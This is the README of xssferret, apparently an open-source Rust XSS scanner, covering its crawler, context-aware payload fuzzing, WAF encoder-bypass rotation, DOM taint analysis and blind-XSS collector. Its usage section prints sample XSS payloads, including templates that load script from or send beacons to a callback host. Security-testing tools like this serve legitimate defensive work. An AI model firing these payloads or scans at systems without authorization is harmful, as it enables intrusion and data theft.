# xssferret 🦀

[![Rust](https://img.shields.io/badge/Rust-stable-orange?logo=rust)](https://rustup.rs)
[![License: MIT](https://img.shields.io/badge/License-MIT-blue.svg)](LICENSE)
[![Version](https://img.shields.io/badge/version-0.11.0-green.svg)](Cargo.toml)

A fast, single-binary Rust XSS scanner that combines the best techniques
from Dalfox, XSStrike, kxss/Gxss, Burp DOM Invader, XSS Hunter and
OWASP ZAP's spider — reflection analysis, context-aware payloads,
encoder-bypass rotation, DOM taint tracking, blind-XSS tooling and
headless-browser confirmation in one CLI.

```
 __  __ ____ ____  _____ ____  ____  ____  _____ _____
 \ \/ // ___/ ___||  ___| ____|  _ \|  _ \| ____|_   _|
  \  / \___ \___ \| |_  |  _| | |_) | |_) |  _|   | |
  /  \  ___) |__) |  _| | |___|  _ <|  _ <| |___  | |
 /_/\_\|____/____/|_|   |_____|_| \_\_| \_\_____| |_|
╭────────────────────────────────────────────────────────────╮
│ 🦀 xssferret — Rust XSS scanner                           │
│ reflected / DOM / stored / blind                          │
│ Author  : Sunjid Ahmed                                    │
│ GitHub  : https://github.com/r00tsunjid                   │
│ Version : 0.11.0                                           │
╰────────────────────────────────────────────────────────────╯
```

(In a terminal the logo is a per-character **truecolor gradient** and
the panel border is gradient too — pick a palette with
`--theme neon|ocean|sunset|mono`.)

**Author:** Sunjid Ahmed · **GitHub:** https://github.com/r00tsunjid

## ⚠️ Authorized testing only

Use this tool **only** on systems you own or have explicit written
permission to test (your own labs, CTFs, in-scope bug-bounty programs).
Scanning or injecting payloads into systems without authorization may be
illegal. The author accepts no liability for misuse.

## Features

| Feature | Inspired by |
|---|---|
| **Colorful CLI theme** — per-character **truecolor gradient** ASCII banner + boxed info panel (author/GitHub/version) on startup + `--help`, `--theme neon\|ocean\|sunset\|mono`, icon tags (`[✖ VULN]`, `[✔ OK]`, `[⚠ warn]`), gradient progress bar, boxed summary table; honors `NO_COLOR`, `TERM=dumb` and non-TTY pipes (stdout/JSON stay clean), `--color auto\|always\|never`, `--no-banner` | Dalfox / XSStrike CLI |
| Reflection check + **per-char survival classification** (`raw` / `entity_encoded` / `url_encoded` / `stripped` / `transformed`, `--per-char`) | kxss / Gxss |
| **Multi-context detection** — every context a value lands in (HTML, attribute ×3, script, comment, URL attr, CSS), priority-ordered | XSStrike |
| Context-aware payload fuzzing across all contexts, confirmed only on executable landing (see Accuracy rules) | XSStrike / Dalfox |
| **Encoder-bypass rotation** (`--encoders`): raw → HTML-entity → URL → case-toggle → JS-unicode → double-URL → null-byte | Dalfox |
| **Manual payload crafting** — `--payload` (repeatable), `--payload-file`, `--payload-template` with `{marker}`/`{callback}` placeholders on `scan`/`full`/`domain`, tried **before built-ins** (with encoder rotation when a WAF is detected); `payloads` command crafts variants via `--tag`/`--event`/`--attr`/`--js` and `--encode entity\|url\|double-url\|unicode\|case\|hex` | XSStrike / Dalfox custom payloads |
| **WAF fingerprinting** (Cloudflare, Akamai, Sucuri, Imperva, AWS WAF, ModSecurity) | XSStrike |
| GET, **POST form and POST JSON** parameter testing (`--post`, `--json`) | Dalfox |
| **Header reflection** check — User-Agent / Referer / X-Forwarded-For (`--scan-headers`) | XSS Hunter |
| **Same-origin crawler** — links, forms, `robots.txt`/`sitemap.xml` seeding, JS-mined API endpoints, concurrent fetching; `--render` loads each page in headless Chrome and collects links/forms from the **post-JS DOM** (SPA routes, JS-injected forms); `--render-interact` also **scrolls + clicks safe buttons/links**; `--render-type` **types into search/text fields + fills safe forms** (search forms submitted, others filled only); `--login-url/--username/--password-env` **fills + submits the login form** in Chrome first (password from env var only, never CLI/logged), **follows SSO redirects** to third-party IdPs (Okta/Microsoft/Google/Auth0/Keycloak/… — clicks “Sign in with SSO” entry points and fills credentials on whichever host the form lands), `--totp-env` adds the **MFA/TOTP second factor**, and `--login-steps FILE` runs a **multi-step login** (JSON steps, secrets env-named); `--depth` / `--include-subdomains` control scope | OWASP ZAP spider |
| **`domain` sweep** — one domain in, everything tested: deep crawl + robots/sitemap + JS mining + **built-in common-path probing** + **Wayback CDX archive URLs** (dead ones dropped by a **live pre-check of ALL archived URLs by default**, bounded concurrency `--wayback-check-concurrency N` (default 20), cap with `--wayback-check-limit N`, skip with `--no-wayback-check`) + **parameter discovery** (common param names, reflection-confirmed; with `--stored`/`--blind` also a **stored/blind marker pass** for non-reflecting params), deduped, **all discovered URLs saved to `urls.txt` before scanning** (`--urls-out FILE`, `--urls-only` = fetch+save only, `--no-urls-out` to skip), then **all param'd URLs + GET/POST forms + DOM** scanned with progress + summary | gau/waybackurls + Dalfox + ZAP |
| **Stored-XSS second-order check** (`--stored`, `--stored-url`, `--stored-wait`) — inject marker+payload, re-fetch same + listing pages; listing/admin check pages are **auto-discovered from the crawl** when no `--stored-url` is given; injections use **batch markers** (unique marker per parameter, each check page fetched **once** and matched against all markers — cost is params + pages, not params × pages), so `--stored-all-pages` re-checking **every discovered/sitemap page** stays cheap; `--stored-host admin.example.com` also re-checks root + listing/admin paths on **extra hosts**; `--verify` confirms execution on the listing page | Dalfox |
| **Built-in rate limiting** (`--rate-limit N` req/sec token bucket shared across threads; Chrome **subresources count and are throttled too** via CDP Fetch interception — every document/script/XHR/image request takes a token; **WebSocket frames are paced in-page** by a `WebSocket.prototype.send` queue at the same rate) + `--delay` | Dalfox |
| **DOM taint tracking** — **real JS AST via oxc** (`oxc_parser`: JS/TS/JSX/TSX, structural source→sink flow through identifiers, members, calls, templates, known-function params/returns, sanitizers, **eval-code taint** — tainted code strings into `eval`/`Function`/`setTimeout(string)` plus recursive parsing of literal eval-built code — and **prototype-pollution shapes** `__proto__`/`Object.assign`/`_.merge`) merged with a tokenizer-based heuristic pass (comments/string contents/regex literals blanked first, template `${}` kept as code, nesting-aware statement splitting) for postMessage/framework-template leads: reassignment/`+=`/`\|\|=`/`??=`, multi-declarator `let a=.., b=..`, concat, template literals, optional chaining, array/object members, destructuring (incl. parameters), **function/class/object-method parameters + returns, closures**, known-sanitizer awareness + inline event-handler scan + **postMessage origin-check detector (CWE-346)** + **framework sinks** (React `dangerouslySetInnerHTML`/`__html`, Vue `v-html`, Angular `[innerHTML]`/`ng-bind-html`/`bypassSecurityTrustHtml`, Svelte `{@html}`) + **dynamic `import()` chunk following** (same-origin, 2 rounds; cross-origin scripts/chunks with `--allow-cross-origin-scripts`) | Burp DOM Invader (static) |
| **Dynamic DOM scan** (`--dynamic` / `--dynamic-dom`) — instrumented headless Chrome, canary in `location.hash`/`search` traced into real sinks | Burp DOM Invader |
| **Headless-browser verification** (`--verify`) — payload must actually execute | Dalfox |
| **Blind XSS** — tokenised payloads, multi-context polyglot, DOM-snapshot capture, token→label persistence, built-in collector (`listen`) with **webhook notifications** (`--webhook`) and **tunnel helper** (`--tunnel auto\|cloudflared\|ngrok\|localtunnel` spawns an installed helper — auto tries each in that order, nothing is downloaded — and prints the public callback URL) and **OOB polling** (`--oob-poll interactsh` spawns an installed `interactsh-client` and prints its payload domain, or `--oob-poll https://…` polls a JSON/text interaction endpoint with dedupe; hits logged + webhook-notified) | XSS Hunter |
| Text / JSON / **HTML reports with remediation notes**, URL-list + stdin pipeline, `--threads` concurrency | Dalfox |

Accuracy rules (v0.11): verbatim reflection alone is **not** XSS.
A finding is `reflected_unencoded` / `stored_unencoded` only when a
*new* occurrence (baseline-differential: static payload examples in
the page are discounted) lands somewhere it can execute — the exact
landing spot is re-classified (quoted-attribute / script-string /
template / code state, `<textarea>`/`<title>`/`<xmp>`/comment/style
inert elements) and the payload shape must break out of it — in an
HTML document (JSON/text/XML reflections are `reflected_non_html`),
not on a WAF/auth block page (`reflected_blocked`), and not inert
(`reflected_inert`). Every finding carries a **confidence score**
(0–100 + reasons; verified execution = 100, verified
non-execution = 10 and not counted as `confirmed`), its
**reflection encoding** (raw/entity/url/js-unicode/…) and
**landing context**. Findings are **deduped** by
host+path+param+status (`occurrences` counts folded duplicates,
`--no-dedupe` disables). `domain` verifies findings in headless
Chrome **by default** when Chrome is available (`--no-verify`
disables); `scan`/`full` keep `--verify` opt-in. Blind payloads are
injected even when the parameter does not reflect (stored/blind
params), and stay low-confidence until a callback hit. Measured on
the labeled local demo in `examples/accuracy_demo.py` (41 cases:
reflected html/attr/script/comment/url/textarea/title/xmp/style,
encoded/inert/non-HTML/blocked safe cases, DOM, stored, blind):
v0.10.0 scored TP=15 FP=11 FN=1 TN=6 (precision 0.577,
accuracy 0.636, 33 cases); v0.11.0 scores TP=22 FP=0 FN=0 TN=19
(precision/recall/accuracy 1.000 on the 41-case demo, blind +
dedupe checks pass, headless-verify agreement 29/30 with the one
miss being the CSP-blocked case verification correctly rejects).
It is our own labeled demo, so treat 1.000 as regression
protection, not a real-world guarantee. Static DOM
hits are still leads, not proof — confirm with `--dynamic`.

## Install

Requires Rust (https://rustup.rs). `--verify` / `--dynamic` also need a
local Chrome/Chromium (auto-detected, or pass `--chrome-path`).

One command (installs the `xssferret` binary to `~/.cargo/bin`):

```bash
cargo install --git https://github.com/r00tsunjid/xssferret
xssferret --help
```

Or build from source:

```bash
git clone https://github.com/r00tsunjid/xssferret
cd xssferret
cargo build --release
# binary: target/release/xssferret
```

## Usage

```bash
# ONE DOMAIN IN, EVERYTHING TESTED: deep crawl + robots/sitemap + JS
# mining + common paths + Wayback CDX + parameter discovery, then scan
# ALL param'd URLs + forms + DOM (progress on stderr, summary in report)
xssferret domain example.com
xssferret domain example.com --include-subdomains --max-pages 500 --depth 6 \
  --threads 10 --rate-limit 5 --render-interact --verify --stored \
  --format html --output report.html
# opt out of pieces: --no-wayback --no-common-paths --no-param-discovery
# cap targets: --max-scan-targets 100 (default 0 = test everything found)
# Discovered URLs are saved to urls.txt (one per line, deduped) BEFORE
# scanning starts; rename it or fetch-only:
xssferret domain example.com --urls-out found-urls.txt
xssferret domain example.com --urls-only            # fetch + save urls.txt, no scan
xssferret domain example.com --urls-only --urls-out recon/urls.txt
xssferret domain example.com --no-urls-out          # don't write the file
# …then reuse the saved list any time:
xssferret scan --list urls.txt --threads 10

# Crawl: map links, forms, robots/sitemap seeds, JS endpoints
# (also saves discovered URLs to urls.txt; --urls-out FILE / --no-urls-out)
xssferret crawl "https://target.example/" --max-pages 40
xssferret crawl "https://target.example/" --urls-out crawl-urls.txt
# SPA? Render JS in headless Chrome first, politely (5 req/sec max)
xssferret crawl "https://target.example/" --max-pages 40 --render --rate-limit 5
# Type into search fields + fill forms while rendering (search submitted)
xssferret crawl "https://target.example/" --render-type
# Authenticated crawl: login form filled in Chrome (password from env only)
export XF_PW='your-password'
xssferret domain example.com --render-type \
  --login-url https://example.com/login --username alice --password-env XF_PW
# MFA: TOTP secret (base32 or otpauth:// URL) from env, code auto-filled
export XF_TOTP='JBSWY3DPEHPK3PXP'
xssferret domain example.com --render \
  --login-url https://example.com/login --username alice \
  --password-env XF_PW --totp-env XF_TOTP
# Multi-step login (username page -> tenant page -> TOTP page):
# JSON steps, every secret named as an env var (examples/login-steps.json)
xssferret domain example.com --render --login-steps login-steps.json
# Cross-origin CDN scripts/chunks in DOM taint + JS mining (opt-in):
xssferret scan "https://target.example/page?q=x" --allow-cross-origin-scripts
xssferret dom "https://target.example/page" --allow-cross-origin-scripts
# Pick a color theme (global flag, any command)
xssferret --theme sunset domain example.com
xssferret --theme mono scan "https://target.example/search?q=test" 

# Scan: reflection + multi-context + payload fuzzing
xssferret scan "https://target.example/search?q=test"

# Deep scan: per-char classification, header reflection, encoder rotation,
# WAF hint, browser verification + dynamic DOM canary
xssferret scan "https://target.example/search?q=test" \
  --per-char --scan-headers --encoders --verify --dynamic-dom

# Stored XSS: inject, then re-check listing pages (+ browser-verify).
# No --stored-url? Listing/admin pages are auto-discovered by crawling.
xssferret scan "https://target.example/comment?msg=hi" --stored --verify
# Stored payload renders on a separate admin host? Re-check there too:
xssferret scan "https://target.example/comment?msg=hi" --stored \
  --stored-host admin.example.com
# Sitemap-wide: re-check EVERY discovered page, not just listing/admin:
xssferret domain example.com --stored --stored-all-pages
# Wayback: ALL archived URLs live-checked by default (concurrency 20);
# cap it or skip it:
xssferret domain example.com --wayback-check-all

# POST form / JSON body parameters
xssferret scan "https://target.example/submit?msg=hi" --post
xssferret scan "https://target.example/api/comment?msg=hi" --post --json

# DOM XSS only (static taint + postMessage; add --dynamic for real browser)
xssferret dom "https://target.example/page" --dynamic

# Everything: crawl (JS-rendered), then scan every param'd URL + DOM
xssferret full "https://target.example/search?q=test" \
  --render --rate-limit 5 --format html --output report.html

# Authenticated, one param, JSON report
xssferret scan "https://target.example/profile?name=x" --param name \
  --cookie "session=abc123" --format json --output report.json

# Pipeline mode (gau / waybackurls style), concurrent
cat urls.txt | xssferret scan --list - --threads 10 --format json

# Blind XSS: generate tokenised payloads, run your own collector
xssferret blind --callback https://your-id.oast.site --label ticket_subject
xssferret listen --port 8000 --webhook https://hooks.slack.com/services/XXX
# no public IP? let xssferret spawn the tunnel and print the callback URL:
xssferret listen --port 8000 --tunnel auto   # cloudflared -> ngrok -> localtunnel
xssferret listen --port 8000 --tunnel cloudflared   # or ngrok / localtunnel
# (needs a tunnel helper installed; nothing is downloaded --
#  otherwise it prints install steps and keeps collecting locally)
# interact.sh OOB: spawn installed interactsh-client, print payload
# domain for --blind, log/webhook every interaction:
xssferret listen --port 8888 --oob-poll interactsh
# …or poll a self-hosted OOB endpoint (JSON array/{data:[...]}/lines):
xssferret listen --port 8888 --oob-poll https://oob.example/poll --oob-interval 10 --oob-token-env OOB_TOKEN
# …or inject blind payloads during a scan (opt-in)
xssferret scan "https://target.example/feedback?msg=hi" \
  --blind "https://your-id.oast.site" --blind-inject

# Manual payloads: tried BEFORE built-ins on scan/full/domain
# (encoder rotation auto-on for them when a WAF is detected)
xssferret scan "https://target.example/search?q=test" \
  --payload "<svg onload=alert(1)>" --payload "<details open ontoggle=alert(1)>"
xssferret scan "https://target.example/search?q=test" --payload-file my-payloads.txt
xssferret domain example.com --payload-file my-payloads.txt \
  --payload-template "<svg onload=fetch('{callback}/hit?m={marker}')>" \
  --blind "https://your-id.oast.site"
# my-payloads.txt: one payload per line, # comments ok, {marker}/{callback} expand

# Print / craft payloads only (no requests sent)
xssferret payloads --context attribute_double
xssferret payloads --context script --blind "https://your-id.oast.site"
# Craft variants: tag + event + attr + JS body, context breakout prefix
xssferret payloads --tag svg --event onload --attr "class=x" --js "alert(1)"
xssferret payloads --tag img --attr "src=x" --context attribute_double
xssferret payloads --tag details --event ontoggle
# Encode variants (repeatable): entity|url|double-url|unicode|case|hex
xssferret payloads --tag svg --encode entity --encode hex
xssferret payloads --payload "<svg onload=alert(1)>" --encode url
xssferret payloads --payload-template "<script src={callback}/x.js></script>" \
  --blind "https://your-id.oast.site" > crafted.txt
```

Run `xssferret <command> --help` for all options (`--timeout`, `--delay`,
`--chrome-path`, `--verify-timeout`, `--reflect-only`, …).

Global UI flags (any command): `--no-banner` hides the banner;
`--color auto|always|never` controls ANSI colors (`auto` = TTY only and
honors `NO_COLOR`; banner/progress go to stderr, so JSON reports and
payload piping on stdout stay clean); `--theme neon|ocean|sunset|mono`
picks the truecolor palette (default `neon`).

## How it works

0. **Domain sweep** (`domain`) — Wayback CDX archive URLs (dead ones
   dropped by a HEAD/GET live pre-check of **all** archived URLs by
   default at bounded concurrency `--wayback-check-concurrency`
   (default 20); cap with `--wayback-check-limit N`, skip with
   `--no-wayback-check`) + common-path
   probing seed a deep crawl; JS endpoints are mined; parameter
   discovery probes each unique path once with ~50 common param names
   (distinct markers, reflection = candidate); with `--stored` or
   `--blind` a second **stored/blind marker pass** plants a distinct
   marker per param and re-fetches listing pages, so non-reflecting
   stored params are found too (blind beacons mark candidates);
   everything is deduped
   (path + param-name set). **All discovered URLs are written to
   `urls.txt`** (one per line, exact-deduped; `--urls-out FILE` to
   rename, `--no-urls-out` to skip) right after the crawl and again
   with parameter/form targets included — always **before scanning**.
   `--urls-only` stops there: fetch + save, no parameter discovery or
   scanning, ready for `xssferret scan --list urls.txt`. Otherwise
   **all** param'd URLs, GET/POST forms and DOM surfaces are scanned,
   with progress and a summary block.
1. **Crawl** (optional) — same-origin BFS seeded from `robots.txt` /
   `sitemap.xml`; forms and JS-mined endpoints (`fetch`, `axios`, `$.ajax`,
   XHR, `/api/` paths) are collected for follow-up. `--render` also loads
   every page in headless Chrome and extracts links/forms from the
   post-JS DOM, so SPA-injected routes and forms are found.
   `--render-interact` scrolls/clicks, `--render-type` types into
   search/text fields and fills safe form fields (only search forms
   are submitted), and `--login-url` + `--username` +
   `--password-env` fills and submits the login form once so
   authenticated routes render (password read from the named env
   var only — never a CLI value, never logged); `--totp-env` fills
   the MFA/TOTP code after the password step, and `--login-steps`
   runs a JSON multi-step sequence (navigate / fill selector /
   click / TOTP / wait, secrets always env-named).
2. **Baseline + WAF fingerprint** — headers/cookies/body matched against
   known WAF signatures so you know when to rotate encoders.
3. **Reflection + context** — marker probe records *every* context it
   lands in; `--per-char` probes each meta-character individually between
   unique markers and classifies exactly what survived.
4. **Payload confirmation** — context payloads tried most-exploitable
   first; `--encoders` rotates encodings until the raw payload survives.
5. **DOM analysis** — a real JS AST pass (oxc, JS/TS/JSX/TSX) tracks
   structural source→sink flow incl. eval-code taint and
   prototype-pollution shapes; a tokenizer pass blanks comments, string
   contents and regex literals (template `${}` stays code), then
   taint tracking follows
   `location.hash` → variable → `innerHTML` through reassignments, `+=`,
   concat, template literals, optional chaining, array/object
   members, destructuring, function/class/object-method
   parameters/returns and closures, **across files** (inline +
   external scripts analysed together — same-origin by default,
   cross-origin with `--allow-cross-origin-scripts` — including
   **dynamic `import()` chunks** followed two rounds; framework HTML
   bindings — React `dangerouslySetInnerHTML`, Vue `v-html`, Angular
   `[innerHTML]`, Svelte `{@html}` — are flagged as sinks; known
   sanitizers like `DOMPurify.sanitize` clear taint), flags
   `postMessage` handlers
   using `event.data` without an `event.origin` check, and
   `--dynamic` confirms real flows in instrumented headless Chrome.
6. **Browser verification** (`--verify`) — confirmed payloads replayed
   with a unique alert marker; only real execution earns `verified: true`.
7. **Blind XSS** — tokenised beacons (incl. polyglot + DOM-snapshot
   capture) traceable via `blind_xss_tokens.json`; `listen` logs hits
   with label lookup to `blind_xss_hits.jsonl`, can POST each hit to
   a `--webhook` (Slack/Discord/generic JSON), spawn a tunnel helper
   (`--tunnel`), and poll an OOB source (`--oob-poll interactsh` =
   installed `interactsh-client`, or an HTTP poll endpoint).
8. **Stored XSS** (`--stored`) — injects a unique marker + payload per
   parameter (batch markers), then fetches each check page **once**
   and matches all markers against it: the same URL and the check pages (auto-discovered
   listing/admin pages, explicit `--stored-url`, extra `--stored-host`
   hosts, or **every discovered/sitemap page** with
   `--stored-all-pages`):
   payload verbatim = `stored_unencoded`, marker only =
   `stored_marker_only`. `--verify` loads the listing page in Chrome to
   confirm the stored payload actually executes.
9. **Rate limiting** — `--rate-limit N` is a token bucket (burst = N)
   shared across `--threads`, the crawler and Chrome: CDP Fetch
   interception pauses **every subresource request** (document,
   scripts, XHR, images) until it takes a token, so browser traffic
   is throttled for real, not just counted per page load; `--delay`
   adds a fixed per-request pause on top.
10. **Report** — text, JSON (pipelines) or self-contained HTML with
   per-category remediation notes.

## Honest limitations

- Static DOM taint tracking now runs a real JS AST pass (oxc:
  JS/TS/JSX/TSX) merged with the tokenizer heuristic, and follows
  structural source→sink flow, known-function params/returns,
  sanitizers, eval-code taint (tainted strings into
  `eval`/`Function`/`setTimeout(string)`, literal eval-built code
  parsed recursively) and prototype-pollution shapes — but it is
  still heuristic taint, not full semantic/dataflow analysis:
  minified/framework internals, unknown sanitizers, dynamically
  built code beyond literal eval strings, and cross-file flows the
  concatenation cannot line up can still fool it, and a framework
  binding flag is a lead (the value may be sanitized upstream) —
  confirm with `--dynamic`. Scripts over 2 MB skip the AST pass
  (heuristic still runs). Building needs Rust 1.99+ (oxc 0.165).
- `--render` / `--render-interact` / `--render-type` need a local
  Chrome/Chromium. Interact scrolls and clicks safe buttons/links
  (navigation suppressed, destructive labels and form submits
  skipped); type fills search/text-like fields and submits **search
  forms only** (other forms are filled, never submitted, so no data
  is created). Login supports one username+password form, a TOTP
  second factor (`--totp-env`), JSON multi-step sequences
  (`--login-steps`), and **SSO redirect following** (IdP hosts like
  Okta/Microsoft/Google/Auth0/Keycloak detected, “Sign in with SSO”
  entry points clicked, credentials filled on the IdP page) — but
  CAPTCHA, WebAuthn/passkeys and push-approval MFA are not handled,
  and a failed login just continues unauthenticated (a warning is
  printed; secrets are never logged).
- `--stored` auto-discovers listing/admin-looking pages from the
  crawl, `--stored-url` names pages explicitly, `--stored-host`
  re-checks extra hosts, and `--stored-all-pages` re-checks every
  discovered/sitemap page — batch markers keep that at one fetch
  per page total (not per parameter) — but a stored payload
  rendering only on a page/host the crawl never reached
  (auth-walled admin, a different app) is still missed.
- Blind XSS has no hosted SaaS and downloads nothing:
  `listen --tunnel auto|cloudflared|ngrok|localtunnel` spawns an
  already-installed tunnel helper (auto tries each in that order)
  and prints the callback URL. `--oob-poll interactsh` likewise
  spawns an installed official `interactsh-client` (the interact.sh
  RSA/AES registration protocol is not reimplemented in-process) or
  `--oob-poll https://…` polls an HTTP interaction endpoint;
  Burp Collaborator remains manual. `--webhook` notifies per hit.
- `--rate-limit` counts scanner/crawler HTTP requests and, via CDP
  Fetch interception, every Chrome subresource request in this
  process; WebSocket frames after the upgrade handshake are paced
  by an in-page `send()` queue at the same rate (approximate,
  per-page; the handshake itself is Fetch-throttled). Other tools
  you run in parallel are not counted.
- `domain` Wayback CDX and common-path probing add requests before
  the crawl (`--no-wayback` / `--no-common-paths` to skip). Archived
  URLs get a live pre-check (HEAD, GET fallback) of **all** of them
  by default at bounded concurrency (`--wayback-check-concurrency`,
  default 20; cap with `--wayback-check-limit N`, skip with
  `--no-wayback-check`) and dead ones are dropped — on archive-heavy
  domains that default is many requests, so cap it when politeness
  matters more than coverage. Parameter discovery confirms
  reflecting params directly; the stored/blind marker pass (with
  `--stored`/`--blind`) confirms stored params on the check pages it
  re-fetches, while blind-only candidates are unconfirmed until a
  callback hit arrives.

## Roadmap

- [x] Headless-browser verification
- [x] Crawler + JS endpoint mining
- [x] POST / JSON parameter testing
- [x] WAF fingerprinting + encoder rotation
- [x] Dynamic DOM canary scan
- [x] Stored-XSS second-order check (inject, re-fetch listing pages)
- [x] JS-rendering crawler (`--render`)
- [x] Built-in rate limiting (`--rate-limit`)
- [x] Blind-XSS webhook notifications (`--webhook`)
- [x] `domain` sweep (Wayback CDX + common paths + parameter discovery)
- [x] Render interaction (`--render-interact` scroll/click)
- [x] Cross-file DOM taint, stored auto-discovery, Chrome rate-limit counting
- [x] Blind tunnel helper (`listen --tunnel cloudflared|ngrok`)
- [x] Discovered-URLs file (`domain`/`crawl --urls-out`, default `urls.txt`; `--urls-only`)
- [x] Professional CLI theme (banner + author/GitHub, colorized findings/progress, `NO_COLOR` aware)
- [x] Manual payload crafting (`--payload`/`--payload-file`/`--payload-template`, `payloads --tag/--event/--attr/--encode`)
- [x] Truecolor gradient themes (`--theme neon|ocean|sunset|mono`, boxed panel + summary table)
- [x] Render typing/form fill (`--render-type`) + login form fill (`--login-url/--username/--password-env`)
- [x] Stored check on extra hosts (`--stored-host`), stored/blind marker param discovery
- [x] Wayback dead-URL live pre-check, framework DOM sinks, dynamic `import()` following
- [x] Tokenizer DOM taint (comments/strings/regex blanked, class/object methods), `--allow-cross-origin-scripts`
- [x] Multi-step login (`--login-steps`) + MFA TOTP (`--totp-env`)
- [x] Stored sitemap-wide re-check (`--stored-all-pages`), `--tunnel auto` (cloudflared/ngrok/localtunnel)
- [x] Chrome subresource rate limiting (CDP Fetch), `--wayback-check-all` (default: all URLs checked)
- [x] Real JS AST DOM taint (oxc) + eval-code taint + prototype-pollution shapes
- [x] SSO redirect following in login, stored batch markers (pages+params, not pages×params)
- [x] Blind `--oob-poll` (interactsh-client / HTTP endpoint), WebSocket frame pacing
- [x] Wayback live-check defaults to ALL archived URLs (`--wayback-check-concurrency`)

## License

MIT
